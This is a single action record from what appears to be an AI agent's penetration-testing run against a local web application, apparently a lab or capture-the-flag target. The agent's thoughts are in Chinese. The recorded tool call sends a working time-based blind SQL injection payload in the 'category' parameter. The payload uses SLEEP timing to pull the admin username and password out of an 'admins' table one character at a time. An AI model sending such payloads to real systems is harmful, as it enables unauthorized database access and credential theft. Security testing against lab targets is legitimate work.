# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提取第5字符验证是否为n(110)以确认admin用户名

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第5字符为n(110), 否则需二分","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),5,1))=110,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"提取第5字符验证是否为n(110)以确认admin用户名","identifier":"sqli_time_blind_char5_n","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

